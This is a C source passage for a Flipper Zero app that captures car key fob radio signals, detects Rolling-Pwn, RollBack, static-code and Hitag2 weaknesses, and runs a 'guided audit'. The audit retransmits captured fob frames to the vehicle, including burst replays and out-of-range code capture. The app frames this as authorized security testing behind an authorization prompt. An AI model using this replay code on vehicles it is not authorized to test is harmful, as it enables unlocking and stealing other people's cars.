#include <furi.h>
#include <furi_hal.h>
#include <furi/core/kernel.h>
#include <furi/core/timer.h>
#include <gui/gui.h>
#include <gui/view.h>
#include <gui/view_dispatcher.h>
#include <gui/elements.h>
#include <gui/modules/submenu.h>
#include <gui/modules/dialog_ex.h>
#include <input/input.h>
#include <storage/storage.h>
#include <lib/subghz/subghz_worker.h>
#include <toolbox/level_duration.h>
#include <notification/notification_messages.h>

#include <stdlib.h>
#include <string.h>
#include <stdio.h>

#include "scenes/car_breaker19_scene_about.h"
#include "car_breaker_analysis.h"
#include "car_breaker_audit.h"

#define TAG "CarBreaker19"

#define CAR_BREAKER_STATUS_MSG_LEN 64
#define KEY_DEBOUNCE_MS 300

typedef struct CarBreakerApp CarBreakerApp;

typedef enum {
    CarBreakerEventUiTick = 1,
} CarBreakerCustomEvent;

typedef enum {
    CarBreakerRegionUSA = 0,
    CarBreakerRegionEU,
    CarBreakerRegionEU868,
} CarBreakerRegion;

typedef enum {
    CarBreakerProfileHondaLegacy = 0,
    CarBreakerProfileHondaModern,
    CarBreakerProfileMiniCas3,
} CarBreakerProfile;

typedef struct {
    const char* name;
    uint32_t frequency;
    const uint8_t* regs;
    size_t regs_size;
    const char* description;
} CarBreakerPreset;

static void car_breaker_start_capture(CarBreakerApp* app);
static void car_breaker_stop_capture(CarBreakerApp* app);
static void car_breaker_audit_finish_capture(CarBreakerApp* app);
static void car_breaker_audit_render(CarBreakerApp* app);
static void car_breaker_show_region_menu(CarBreakerApp* app);
static void car_breaker_show_profile_menu(CarBreakerApp* app);
static void car_breaker_region_menu_callback(void* context, uint32_t index);
static void car_breaker_profile_menu_callback(void* context, uint32_t index);
static uint32_t car_breaker_region_previous_callback(void* context);
static uint32_t car_breaker_profile_previous_callback(void* context);

static const uint8_t car_breaker_preset_hnd1[] = {
    0x02, 0x0D, 0x0B, 0x06, 0x08, 0x32, 0x07, 0x04, 0x14, 0x00, 0x13, 0x02,
    0x12, 0x04, 0x11, 0x36, 0x10, 0x69, 0x15, 0x32, 0x18, 0x18, 0x19, 0x16,
    0x1D, 0x91, 0x1C, 0x00, 0x1B, 0x07, 0x20, 0xFB, 0x22, 0x10, 0x21, 0x56,
    0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

static const uint8_t car_breaker_preset_hnd2[] = {
    0x02, 0x0D, 0x0B, 0x06, 0x08, 0x32, 0x07, 0x04, 0x14, 0x00, 0x13, 0x02,
    0x12, 0x07, 0x11, 0x36, 0x10, 0xE9, 0x15, 0x32, 0x18, 0x18, 0x19, 0x16,
    0x1D, 0x92, 0x1C, 0x40, 0x1B, 0x03, 0x20, 0xFB, 0x22, 0x10, 0x21, 0x56,
    0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

static const CarBreakerPreset car_breaker_presets[] = {
    {
        .name = "433 Wide",
        .frequency = 433920000,
        .regs = car_breaker_preset_hnd1,
        .regs_size = sizeof(car_breaker_preset_hnd1),
        .description = "433.92 MHz wide filter",
    },
    {
        .name = "433 Narrow",
        .frequency = 433920000,
        .regs = car_breaker_preset_hnd2,
        .regs_size = sizeof(car_breaker_preset_hnd2),
        .description = "433.92 MHz narrow filter",
    },
    {
        .name = "315 Wide",
        .frequency = 315000000,
        .regs = car_breaker_preset_hnd1,
        .regs_size = sizeof(car_breaker_preset_hnd1),
        .description = "315 MHz wide filter",
    },
    {
        .name = "315 Narrow",
        .frequency = 315000000,
        .regs = car_breaker_preset_hnd2,
        .regs_size = sizeof(car_breaker_preset_hnd2),
        .description = "315 MHz narrow filter",
    },
    {
        .name = "868 Wide",
        .frequency = 868350000,
        .regs = car_breaker_preset_hnd1,
        .regs_size = sizeof(car_breaker_preset_hnd1),
        .description = "868.35 MHz wide filter",
    },
    {
        .name = "868 Narrow",
        .frequency = 868350000,
        .regs = car_breaker_preset_hnd2,
        .regs_size = sizeof(car_breaker_preset_hnd2),
        .description = "868.35 MHz narrow filter",
    },
};

#define CAR_BREAKER_PRESETS_COUNT (COUNT_OF(car_breaker_presets))

static const char* car_breaker_region_names[] = {
    "USA 315 MHz",
    "EU 433.92 MHz",
    "EU 868 MHz",
};

static const char* car_breaker_profile_names[] = {
    "Honda Legacy (HND1)",
    "Honda Modern (HND2)",
    "Mini CAS3 Hitag2",
};

typedef enum {
    CarBreakerViewSplash,
    CarBreakerViewMenu,
    CarBreakerViewCapture,
    CarBreakerViewAbout,
    CarBreakerViewRegionSelect,
    CarBreakerViewProfileSelect,
    CarBreakerViewAuditSelect,
    CarBreakerViewAudit,
    CarBreakerViewKnown,
    CarBreakerViewKnownDetail,
} CarBreakerView;

typedef enum {
    CarBreakerMenuStart,
    CarBreakerMenuGuidedAudit,
    CarBreakerMenuKnownIssues,
    CarBreakerMenuExportSession,
    CarBreakerMenuAbout,
} CarBreakerMenuIndex;

// Guided audit flow steps. Capture reuses the passive RX engine; everything
// from TxConfirm on transmits frames retained earlier in the same session.
typedef enum {
    CarBreakerAuditStepAuth,
    CarBreakerAuditStepBrief,
    CarBreakerAuditStepCapture,
    CarBreakerAuditStepPrepare,
    CarBreakerAuditStepTxConfirm,
    CarBreakerAuditStepTxRunning,
    CarBreakerAuditStepObserve,
    CarBreakerAuditStepVerdict,
} CarBreakerAuditStep;

struct CarBreakerApp {
    Gui* gui;
    ViewDispatcher* view_dispatcher;
    Submenu* submenu;
    Submenu* region_menu;
    Submenu* profile_menu;
    Submenu* audit_menu;
    Submenu* known_menu;
    DialogEx* splash_dialog;
    DialogEx* capture_dialog;
    DialogEx* audit_dialog;
    DialogEx* known_dialog;
    View* about_view;
    NotificationApp* notifications;
    char capture_header[40];
    char capture_text[192];
    char audit_text[256];

    FuriMutex* lock;
    SubGhzWorker* worker;
    FuriTimer* ui_timer;

    CarBreakerSession session;
    CarBreakerAnalysis analysis;
    CarBreakerAnalysisScratch analysis_scratch;
    CarBreakerPulse pulses[CAR_BREAKER_MAX_PULSES];
    uint16_t pulse_count;

    CarBreakerAuditState* audit;
    CarBreakerAuditStep audit_step;
    CarBreakerAuditTest audit_test;
    uint8_t audit_known_index;
    bool audit_tx_busy;

    uint8_t current_preset_index;
    CarBreakerRegion selected_region;
    CarBreakerProfile selected_profile;
    bool selection_ready;
    bool pending_capture;
    bool pending_audit;
    bool known_dialog_is_export;
    bool radio_initialized;
    bool capturing;
    bool capture_dirty;
    bool overrun;
    bool is_view_transitioning;
    uint32_t last_key_event_time;
    char status_message[CAR_BREAKER_STATUS_MSG_LEN];
    CarBreakerView active_view;
};

static bool car_breaker_is_key_debounced(CarBreakerApp* app) {
    if(!app) return false;
    uint32_t current_time = furi_get_tick();
    if(current_time - app->last_key_event_time < KEY_DEBOUNCE_MS) {
        return false;
    }
    app->last_key_event_time = current_time;
    return true;
}

static void car_breaker_safe_switch_view(CarBreakerApp* app, CarBreakerView view) {
    if(!app || !app->view_dispatcher) return;
    if(app->is_view_transitioning) return;

    app->is_view_transitioning = true;
    app->active_view = view;
    view_dispatcher_switch_to_view(app->view_dispatcher, view);
    app->is_view_transitioning = false;
}

static void car_breaker_update_status(CarBreakerApp* app, const char* text) {
    furi_check(app);
    if(!text) return;
    furi_mutex_acquire(app->lock, FuriWaitForever);
    snprintf(app->status_message, CAR_BREAKER_STATUS_MSG_LEN, "%s", text);
    app->capture_dirty = true;
    furi_mutex_release(app->lock);
}

static void car_breaker_reset_session_locked(CarBreakerApp* app) {
    app->session.count = 0;
    memset(&app->analysis, 0, sizeof(app->analysis));
    app->pulse_count = 0;
    app->capture_dirty = true;
}

static uint8_t car_breaker_select_preset_index(CarBreakerRegion region, CarBreakerProfile profile) {
    const bool narrow = (profile != CarBreakerProfileHondaLegacy);
    if(region == CarBreakerRegionUSA) {
        return narrow ? 3 : 2;
    } else if(region == CarBreakerRegionEU) {
        return narrow ? 1 : 0;
    } else { // CarBreakerRegionEU868
        return narrow ? 5 : 4;
    }
}

static void car_breaker_show_region_menu(CarBreakerApp* app) {
    if(!app) return;
    submenu_set_selected_item(app->region_menu, app->selected_region);
    car_breaker_safe_switch_view(app, CarBreakerViewRegionSelect);
}

static void car_breaker_show_profile_menu(CarBreakerApp* app) {
    if(!app) return;
    submenu_set_selected_item(app->profile_menu, app->selected_profile);
    car_breaker_safe_switch_view(app, CarBreakerViewProfileSelect);
}

static void car_breaker_region_menu_callback(void* context, uint32_t index) {
    CarBreakerApp* app = context;
    if(index >= COUNT_OF(car_breaker_region_names)) {
        index = 0;
    }
    app->selected_region = (CarBreakerRegion)index;
    car_breaker_show_profile_menu(app);
}

static void car_breaker_profile_menu_callback(void* context, uint32_t index) {
    CarBreakerApp* app = context;
    if(index >= COUNT_OF(car_breaker_profile_names)) {
        index = 0;
    }
    app->selected_profile = (CarBreakerProfile)index;
    app->current_preset_index =
        car_breaker_select_preset_index(app->selected_region, app->selected_profile);
    app->selection_ready = true;
    bool start_now = app->pending_capture;
    bool start_audit = app->pending_audit;
    app->pending_capture = false;
    app->pending_audit = false;
    if(start_now) {
        car_breaker_start_capture(app);
        car_breaker_safe_switch_view(app, CarBreakerViewCapture);
    } else if(start_audit) {
        car_breaker_safe_switch_view(app, CarBreakerViewAuditSelect);
    } else {
        car_breaker_safe_switch_view(app, CarBreakerViewMenu);
    }
}

static uint32_t car_breaker_region_previous_callback(void* context) {
    CarBreakerApp* app = context;
    app->pending_capture = false;
    app->pending_audit = false;
    return CarBreakerViewMenu;
}

static uint32_t car_breaker_profile_previous_callback(void* context) {
    UNUSED(context);
    return CarBreakerViewRegionSelect;
}

static void car_breaker_finalize_frame_locked(CarBreakerApp* app) {
    if(app->pulse_count < CAR_BREAKER_MIN_PULSES) {
        app->pulse_count = 0;
        return;
    }

    CarBreakerSession* session = &app->session;
    if(session->count >= CAR_BREAKER_MAX_FRAMES) {
        memmove(
            &session->frames[0],
            &session->frames[1],
            (CAR_BREAKER_MAX_FRAMES - 1) * sizeof(CarBreakerFrame));
        session->count = CAR_BREAKER_MAX_FRAMES - 1;
    }

    uint16_t recorded_pulses = app->pulse_count;

    CarBreakerFrame* frame = &session->frames[session->count++];
    memset(frame, 0, sizeof(CarBreakerFrame));
    frame->timestamp_ms = furi_get_tick();
    frame->pulse_count = recorded_pulses;
    frame->hash = car_breaker_hash_pulses(app->pulses, recorded_pulses);
    frame->preset_index = app->current_preset_index;

    uint64_t duration_sum = 0;
    for(size_t i = 0; i < recorded_pulses; i++) {
        duration_sum += app->pulses[i].duration;
    }
    if(duration_sum > UINT32_MAX) duration_sum = UINT32_MAX;
    frame->duration_us = (uint32_t)duration_sum;
    frame->approx_bits = (uint16_t)(duration_sum / 65);
    if(frame->approx_bits == 0) {
        frame->approx_bits = 1;
    }

    car_breaker_try_decode_hitag2(frame, app->pulses, recorded_pulses, &app->analysis_scratch);

    // Retain raw frames that pass the RKE validity gate or decode as checksum-valid
    // Hitag2 frames (directly from app->pulses with zero stack temporary arrays).
    if(car_breaker_frame_is_valid(frame) ||
       (frame->hitag2_decoded && frame->hitag2_checksum_valid)) {
        car_breaker_audit_retain(
            app->audit,
            app->pulses,
            recorded_pulses,
            frame->timestamp_ms,
            frame->hash,
            frame->preset_index);
    }

    app->pulse_count = 0;
    app->capture_dirty = true;
    car_breaker_recompute_analysis(&app->session, &app->analysis, &app->analysis_scratch);
}

static void car_breaker_worker_overrun_callback(void* context) {
    CarBreakerApp* app = context;
    app->overrun = true;
}

static void car_breaker_worker_pair_callback(void* context, bool level, uint32_t duration) {
    CarBreakerApp* app = context;
    if(!app->capturing) return;

    if(duration > CAR_BREAKER_MAX_PULSE_US) duration = CAR_BREAKER_MAX_PULSE_US;

    furi_mutex_acquire(app->lock, FuriWaitForever);

    // A long low gap terminates the accumulated packet without polluting
    // duration, bit estimates, hashing, or Hitag2 decoding.
    if(!level && duration >= CAR_BREAKER_PACKET_GAP_US) {
        if(app->pulse_count > 0) {
            car_breaker_finalize_frame_locked(app);
        }
        furi_mutex_release(app->lock);
        return;
    }

    if(app->pulse_count >= CAR_BREAKER_MAX_PULSES) {
        car_breaker_finalize_frame_locked(app);
    }

    if(app->pulse_count < CAR_BREAKER_MAX_PULSES) {
        CarBreakerPulse* pulse = &app->pulses[app->pulse_count++];
        pulse->duration = duration;
        pulse->level = level ? 1 : 0;
    }

    furi_mutex_release(app->lock);
}

static void car_breaker_update_capture_display(CarBreakerApp* app) {
    size_t frame_count = 0;
    CarBreakerAnalysis analysis = {0};
    bool capturing = false;
    bool selection_ready = false;
    CarBreakerRegion region = CarBreakerRegionUSA;
    CarBreakerProfile profile = CarBreakerProfileHondaLegacy;

    furi_mutex_acquire(app->lock, FuriWaitForever);
    frame_count = app->session.count;
    analysis = app->analysis;
    capturing = app->capturing;
    selection_ready = app->selection_ready;
    region = app->selected_region;
    profile = app->selected_profile;
    furi_mutex_release(app->lock);

    bool any_detected = analysis.static_code_detected ||
                        analysis.rollback_detected ||
                        analysis.rolling_pwn_detected;

    if(capturing && any_detected) {
        car_breaker_stop_capture(app);
        capturing = false;
    }

    // Header is just "Scanning"
    dialog_ex_set_header(app->capture_dialog, "Scanning", 64, 2, AlignCenter, AlignTop);

    char* ptr = app->capture_text;
    size_t remaining = sizeof(app->capture_text);
    ptr[0] = '\0';

    if(selection_ready && region < COUNT_OF(car_breaker_region_names) &&
       profile < COUNT_OF(car_breaker_profile_names)) {
        car_breaker_appendf(
            &ptr,
            &remaining,
            "%s\n%s\n",
            car_breaker_region_names[region],
            car_breaker_profile_names[profile]);
    } else {
        car_breaker_appendf(&ptr, &remaining, "Select target in menu\n");
    }

    if(any_detected) {
        if(analysis.rolling_pwn_detected) {
            car_breaker_appendf(&ptr, &remaining, "Rolling-Pwn DETECTED!\n");
            if(analysis.rolling_window_ms) {
                car_breaker_appendf(
                    &ptr, &remaining, "Window: %lums\n", (unsigned long)analysis.rolling_window_ms);
            }
        }
        if(analysis.rollback_detected) {
            car_breaker_appendf(&ptr, &remaining, "RollBack SUSPECT!\n");
        }
        if(analysis.static_code_detected) {
            car_breaker_appendf(&ptr, &remaining, "Static Code DETECTED!\n");
        }
    } else {
        car_breaker_appendf(
            &ptr,
            &remaining,
            "Frame Buffer %u/%u\n",
            (unsigned)frame_count,
            (unsigned)CAR_BREAKER_MAX_FRAMES);
        if(frame_count == 0) {
            car_breaker_appendf(&ptr, &remaining, "Waiting for signal...");
        } else {
            car_breaker_appendf(&ptr, &remaining, "Analyzing...");
        }
    }

    if(analysis.hitag2_activity) {
        car_breaker_appendf(
            &ptr,
            &remaining,
            "\nMini UID:%08lX (%u)\n",
            (unsigned long)analysis.hitag2_uid,
            (unsigned)analysis.hitag2_window_size);
        const char* entropy_label = analysis.hitag2_entropy_critical ? "CRIT" :
                                    analysis.hitag2_entropy_low      ? "LOW" :
                                                                       "OK";
        car_breaker_appendf(
            &ptr,
            &remaining,
            "KS H=%.2f (%s)\n",
            (double)analysis.hitag2_entropy_bits_per_byte,
            entropy_label);
    }

    if(analysis.hitag2_keystream_repeat) {
        car_breaker_appendf(&ptr, &remaining, "KS repeat detected!\n");
    }

    if(analysis.hitag2_counter_regression) {
        car_breaker_appendf(&ptr, &remaining, "Counter regression!\n");
    }

    if(analysis.hitag2_key_exposure_risk) {
        car_breaker_appendf(
            &ptr,
            &remaining,
            "Key recovery risk (%u frames)\n",
            (unsigned)analysis.hitag2_uid_frame_count);
    }

    dialog_ex_set_text(app->capture_dialog, app->capture_text, 64, 32, AlignCenter, AlignCenter);
}

static void car_breaker_ui_timer_callback(void* context) {
    CarBreakerApp* app = context;
    if(!app || !app->view_dispatcher) return;
    // Dispatch tick onto the main app thread so we never block FreeRTOS Tmr Svc
    // with mutex waits, thread joins, or GUI state mutations.
    view_dispatcher_send_custom_event(app->view_dispatcher, CarBreakerEventUiTick);
}

static bool car_breaker_custom_event_callback(void* context, uint32_t event) {
    CarBreakerApp* app = context;
    if(!app || event != CarBreakerEventUiTick) return false;

    bool dirty = false;
    furi_mutex_acquire(app->lock, FuriWaitForever);
    dirty = app->capture_dirty;
    app->capture_dirty = false;
    furi_mutex_release(app->lock);

    if(dirty && app->active_view == CarBreakerViewCapture) {
        car_breaker_update_capture_display(app);
    }

    if(app->active_view == CarBreakerViewAudit) {
        if(app->audit_step == CarBreakerAuditStepCapture) {
            furi_mutex_acquire(app->lock, FuriWaitForever);
            uint16_t have = car_breaker_audit_capture_count(app->audit);
            furi_mutex_release(app->lock);
            if(app->capturing && have >= app->audit->target_frames) {
                car_breaker_audit_finish_capture(app);
            }
        }
        // Progress counts and the static-test settle countdown both tick
        car_breaker_audit_render(app);
    }

    return true;
}

static void car_breaker_apply_preset(CarBreakerApp* app, uint8_t preset_idx) {
    if(preset_idx >= CAR_BREAKER_PRESETS_COUNT) {
        return;
    }

    if(subghz_worker_is_running(app->worker)) {
        subghz_worker_stop(app->worker);
        furi_hal_subghz_stop_async_rx();
    }
    furi_hal_subghz_idle();

    const CarBreakerPreset* preset = &car_breaker_presets[preset_idx];
    furi_hal_subghz_load_custom_preset(preset->regs);
    furi_hal_subghz_set_frequency_and_path(preset->frequency);
    furi_hal_subghz_flush_rx();
    furi_hal_subghz_rx();

    furi_hal_subghz_start_async_rx(subghz_worker_rx_callback, app->worker);
    subghz_worker_start(app->worker);

    app->current_preset_index = preset_idx;
    app->capture_dirty = true;
}

static void car_breaker_start_capture(CarBreakerApp* app) {
    if(!app || app->capturing) return;
    if(!app->selection_ready) {
        app->pending_capture = true;
        car_breaker_show_region_menu(app);
        return;
    }

    app->pending_capture = false;

    car_breaker_update_status(app, "Listening...");
    dialog_ex_set_center_button_text(app->capture_dialog, "Stop");

    furi_hal_subghz_reset();
    furi_hal_subghz_idle();
    app->radio_initialized = true;

    subghz_worker_set_context(app->worker, app);
    subghz_worker_set_pair_callback(app->worker, car_breaker_worker_pair_callback);
    subghz_worker_set_overrun_callback(app->worker, car_breaker_worker_overrun_callback);

    car_breaker_apply_preset(app, app->current_preset_index);

    furi_mutex_acquire(app->lock, FuriWaitForever);
    app->pulse_count = 0;
    app->capturing = true;
    app->overrun = false;
    furi_mutex_release(app->lock);

    if(!app->ui_timer) {
        app->ui_timer =
            furi_timer_alloc(car_breaker_ui_timer_callback, FuriTimerTypePeriodic, app);
    }
    furi_timer_start(app->ui_timer, furi_ms_to_ticks(250));
}

static void car_breaker_stop_capture(CarBreakerApp* app) {
    if(!app->capturing) return;
    app->pending_capture = false;

    app->capturing = false;

    if(subghz_worker_is_running(app->worker)) {
        subghz_worker_stop(app->worker);
        furi_hal_subghz_stop_async_rx();
    }
    furi_hal_subghz_idle();

    // The guided audit keeps the UI timer alive for its progress display
    if(app->ui_timer && app->active_view != CarBreakerViewAudit) {
        furi_timer_stop(app->ui_timer);
    }
    car_breaker_update_status(app, "Capture paused");
    dialog_ex_set_center_button_text(app->capture_dialog, "Back");
}

// ---------------------------------------------------------------------------
// Guided audit: transmit machinery
// ---------------------------------------------------------------------------

typedef struct {
    const int32_t* durations;
    uint16_t count;
    uint16_t index;
} CarBreakerTxFeed;

static LevelDuration car_breaker_audit_tx_yield(void* context) {
    CarBreakerTxFeed* feed = context;
    if(feed->index >= feed->count) {
        return level_duration_reset();
    }
    int32_t signed_duration = feed->durations[feed->index++];
    uint32_t duration =
        (signed_duration < 0) ? (uint32_t)(-signed_duration) : (uint32_t)signed_duration;
    if(duration == 0) duration = 1;
    return level_duration_make(signed_duration >= 0, duration);
}

/** Transmit one retained frame with the preset it was captured with. */
static bool
    car_breaker_audit_transmit_frame(CarBreakerApp* app, const CarBreakerAuditFrame* frame) {
    if(!app || !frame || !frame->valid) return false;
    if(app->capturing) {
        car_breaker_stop_capture(app);
    }

    const CarBreakerPreset* preset = NULL;
    if(frame->preset_index < CAR_BREAKER_PRESETS_COUNT) {
        preset = &car_breaker_presets[frame->preset_index];
    } else {
        preset = &car_breaker_presets[app->current_preset_index];
    }

    furi_hal_subghz_idle();
    furi_hal_subghz_load_custom_preset(preset->regs);
    furi_hal_subghz_set_frequency_and_path(preset->frequency);
    app->radio_initialized = true;

    CarBreakerTxFeed feed = {
        .durations = frame->durations,
        .count = frame->count,
        .index = 0,
    };

    bool started = furi_hal_subghz_start_async_tx(car_breaker_audit_tx_yield, &feed);
    if(!started) {
        // TX refused, e.g. regulation-locked firmware
        furi_hal_subghz_idle();
        return false;
    }

    uint32_t started_at = furi_get_tick();
    while(!furi_hal_subghz_is_async_tx_complete()) {
        if(furi_get_tick() - started_at > 3000) {
            break;
        }
        furi_delay_ms(10);
    }

    furi_hal_subghz_stop_async_tx();
    furi_hal_subghz_idle();
    return true;
}

/** Run one audit replay step; a RollBack burst sends its frames back to back. */
static bool car_breaker_audit_run_tx_step(CarBreakerApp* app) {
    CarBreakerAuditState* audit = app->audit;
    if(audit->replay_count == 0 || audit->replay_done >= audit->replay_count) {
        audit->last_tx_ok = false;
        return false;
    }
    bool burst = (audit->test == CarBreakerAuditTestRollBack);
    bool ok = true;

    do {
        const CarBreakerAuditFrame* frame = car_breaker_audit_plan_frame(audit, audit->replay_done);
        if(!frame) break;

        char line[96];
        snprintf(
            line,
            sizeof(line),
            "Replay %u/%u: %s",
            audit->replay_done + 1,
            audit->replay_count,
            car_breaker_audit_test_name(audit->test));
        car_breaker_update_status(app, line);

        ok = car_breaker_audit_transmit_frame(app, frame);
        furi_mutex_acquire(app->lock, FuriWaitForever);
        car_breaker_audit_log(
            audit,
            "Replay %u/%u: tx=%s",
            audit->replay_done + 1,
            audit->replay_count,
            ok ? "ok" : "BLOCKED");
        furi_mutex_release(app->lock);
        audit->replay_done++;

        if(!ok) break;
        if(burst && audit->replay_done < audit->replay_count) {
            furi_delay_ms(CAR_BREAKER_AUDIT_BURST_GAP_MS);
        }
    } while(burst && audit->replay_done < audit->replay_count);

    audit->last_tx_ok = ok;
    if(!ok) {
        audit->tx_blocked = true;
    }
    return ok;
}

// ---------------------------------------------------------------------------
// Guided audit: flow control
// ---------------------------------------------------------------------------

static void car_breaker_audit_finish_capture(CarBreakerApp* app) {
    car_breaker_stop_capture(app);
    // The retention ring keeps the raw frames for the transmit phase; the
    // analysis session data stays untouched for passive findings.
    app->audit_step =
        (app->audit_test == CarBreakerAuditTestRollingPwn) ? CarBreakerAuditStepPrepare :
                                                              CarBreakerAuditStepTxConfirm;

    CarBreakerAuditState* audit = app->audit;
    furi_mutex_acquire(app->lock, FuriWaitForever);
    car_breaker_audit_set_active(audit, false);
    car_breaker_audit_log(audit, "Capture done: %u frames", car_breaker_audit_capture_count(audit));
    car_breaker_audit_build_plan(audit);
    car_breaker_audit_log(
        audit, "Plan: %u replay(s), bounded at %u", audit->replay_count, CAR_BREAKER_AUDIT_MAX_REPLAYS);
    furi_mutex_release(app->lock);
}

static void car_breaker_audit_set_verdict(CarBreakerApp* app, CarBreakerAuditVerdict verdict) {
    CarBreakerAuditState* audit = app->audit;
    audit->verdict = verdict;
    app->audit_step = CarBreakerAuditStepVerdict;

    furi_mutex_acquire(app->lock, FuriWaitForever);
    car_breaker_audit_set_active(audit, false);
    car_breaker_audit_log(audit, "VERDICT: %s", car_breaker_audit_verdict_name(verdict));
    if(verdict == CarBreakerAuditVerdictVulnerable) {
        car_breaker_audit_log(
            audit, "Car reacted to replayed code(s): %s mechanism confirmed.", car_breaker_audit_test_name(audit->test));
    } else if(verdict == CarBreakerAuditVerdictNotDetected) {
        car_breaker_audit_log(
            audit, "No reaction within the tested scope; not proof of safety.");
    } else if(verdict == CarBreakerAuditVerdictInconclusive && audit->tx_blocked) {
        car_breaker_audit_log(
            audit, "TX blocked by firmware regional lock on this frequency.");
    }
    uint32_t epoch = furi_hal_rtc_get_timestamp();
    bool saved = car_breaker_audit_export_log(audit, epoch);
    if(!saved) {
        FURI_LOG_E(
            TAG,
            "Audit log export failed: " CAR_BREAKER_AUDIT_DIR "/%s%lu.txt",
            CAR_BREAKER_AUDIT_LOG_PREFIX,
            (unsigned long)epoch);
    }
    furi_mutex_release(app->lock);

    // Verdict is terminal: no more live data to refresh
    if(app->ui_timer) {
        furi_timer_stop(app->ui_timer);
    }

    if(verdict == CarBreakerAuditVerdictVulnerable) {
        notification_message(app->notifications, &sequence_error);
    }
}

static const char* car_breaker_audit_step_title(CarBreakerApp* app) {
    switch(app->audit_step) {
    case CarBreakerAuditStepAuth:
        return "Authorization";
    case CarBreakerAuditStepBrief:
        return car_breaker_audit_test_name(app->audit_test);
    case CarBreakerAuditStepCapture:
        return "Audit: Capture";
    case CarBreakerAuditStepPrepare:
        return "Audit: Prepare";
    case CarBreakerAuditStepTxConfirm:
        return "Audit: TX";
    case CarBreakerAuditStepTxRunning:
        return "Audit: Sending";
    case CarBreakerAuditStepObserve:
        return "Audit: Observe";
    case CarBreakerAuditStepVerdict:
        return "Audit Result";
    default:
        return "Guided Audit";
    }
}

static void car_breaker_audit_render(CarBreakerApp* app) {
    CarBreakerAuditState* audit = app->audit;
    const char* header = car_breaker_audit_step_title(app);
    char* text = app->audit_text;
    size_t remaining = sizeof(app->audit_text);

    dialog_ex_set_header(app->audit_dialog, header, 64, 2, AlignCenter, AlignTop);
    dialog_ex_set_left_button_text(app->audit_dialog, NULL);
    dialog_ex_set_right_button_text(app->audit_dialog, NULL);
    dialog_ex_set_center_button_text(app->audit_dialog, "OK");

    switch(app->audit_step) {
    case CarBreakerAuditStepAuth:
        snprintf(
            text,
            remaining,
            "I confirm this vehicle is\n"
            "mine or I am authorized\n"
            "to test it. Only signals\n"
            "captured in this session\n"
            "will be transmitted.");
        dialog_ex_set_center_button_text(app->audit_dialog, "I Agree");
        break;

    case CarBreakerAuditStepBrief: {
        const char* brief = car_breaker_audit_test_brief(app->audit_test);
        const char* preset_name = car_breaker_presets[app->current_preset_index].name;
        snprintf(text, remaining, "%s\nPreset: %s", brief, preset_name);
        dialog_ex_set_center_button_text(app->audit_dialog, "Start Capture");
        break;
    }

    case CarBreakerAuditStepCapture: {
        uint16_t have = car_breaker_audit_capture_count(audit);
        uint16_t target = audit->target_frames;
        snprintf(
            text,
            remaining,
            "%s\n\nFrames: %u/%u\n%s",
            car_breaker_audit_test_brief(app->audit_test),
            have,
            target,
            have >= audit->min_frames ? "OK to finish early" : "Keep pressing the fob");
        dialog_ex_set_center_button_text(
            app->audit_dialog, have >= audit->min_frames ? "Finish" : "...");
        break;
    }

    case CarBreakerAuditStepPrepare:
        snprintf(
            text,
            remaining,
            "Codes captured out of car\n"
            "range are now unused.\n"
            "Walk back to the vehicle,\n"
            "then start transmitting.");
        dialog_ex_set_center_button_text(app->audit_dialog, "Transmit");
        break;

    case CarBreakerAuditStepTxConfirm: {
        const CarBreakerAuditFrame* frame = car_breaker_audit_plan_frame(audit, 0);
        uint32_t frequency =
            (frame && frame->preset_index < CAR_BREAKER_PRESETS_COUNT) ?
                car_breaker_presets[frame->preset_index].frequency :
                0;
        uint32_t elapsed_s =
            (furi_get_tick() - (audit->last_capture_ms ? audit->last_capture_ms : furi_get_tick())) /
            furi_ms_to_ticks(1000);

        if(app->audit_test == CarBreakerAuditTestStaticCode &&
           elapsed_s < CAR_BREAKER_AUDIT_STATIC_SETTLE_S) {
            snprintf(
                text,
                remaining,
                "Settle delay: wait %lus\n"
                "before replaying the\n"
                "used code (fresh rolling\n"
                "codes would mask the\n"
                "result).",
                (unsigned long)(CAR_BREAKER_AUDIT_STATIC_SETTLE_S - elapsed_s));
            dialog_ex_set_center_button_text(app->audit_dialog, NULL);
        } else {
            snprintf(
                text,
                remaining,
                "Ready to transmit\n"
                "%u frame(s) at\n"
                "%lu.%02lu MHz.\n"
                "Keep the fob away!",
                audit->replay_count,
                frequency / 1000000,
                (frequency / 10000) % 100);
            dialog_ex_set_center_button_text(app->audit_dialog, "Transmit");
        }
        break;
    }

    case CarBreakerAuditStepTxRunning:
        snprintf(
            text,
            remaining,
            "Transmitting replay %u/%u...",
            audit->replay_done + (audit->last_tx_ok ? 0 : 1),
            audit->replay_count);
        dialog_ex_set_center_button_text(app->audit_dialog, NULL);
        break;

    case CarBreakerAuditStepObserve:
        snprintf(
            text,
            remaining,
            "Watch the car:\n"
            "did it unlock, lock or\n"
            "flash the indicators\n"
            "after the replay?");
        dialog_ex_set_left_button_text(app->audit_dialog, "No");
        dialog_ex_set_right_button_text(app->audit_dialog, "Yes");
        dialog_ex_set_center_button_text(app->audit_dialog, NULL);
        break;

    case CarBreakerAuditStepVerdict:
        switch(audit->verdict) {
        case CarBreakerAuditVerdictVulnerable:
            snprintf(
                text,
                remaining,
                "VULNERABLE\n"
                "The car accepted a\n"
                "replayed code (%s).\n"
                "%s",
                car_breaker_audit_test_name(audit->test),
                audit->log_exported ? "Log saved to\n" CAR_BREAKER_AUDIT_DIR : "Log export failed");
            break;
        case CarBreakerAuditVerdictNotDetected:
            snprintf(
                text,
                remaining,
                "NOT DETECTED\n"
                "No reaction within the\n"
                "tested scope. Not a\n"
                "proof of safety.\n%s",
                audit->log_exported ? "Log saved." : "Log export failed");
            break;
        case CarBreakerAuditVerdictInconclusive:
            if(audit->tx_blocked) {
                snprintf(
                    text,
                    remaining,
                    "INCONCLUSIVE\n"
                    "TX blocked by regional\n"
                    "lock on this frequency.\n%s",
                    audit->log_exported ? "Log saved." : "Log export failed");
            } else {
                snprintf(
                    text,
                    remaining,
                    "INCONCLUSIVE\n"
                    "No reaction within the\n"
                    "bounded replay count.\n%s",
                    audit->log_exported ? "Log saved." : "Log export failed");
            }
            break;
        case CarBreakerAuditVerdictAborted:
            snprintf(text, remaining, "ABORTED\nNo signals were sent.");
            break;
        default:
            snprintf(text, remaining, "PENDING");
            break;
        }
        dialog_ex_set_center_button_text(app->audit_dialog, "Back");
        break;
    }

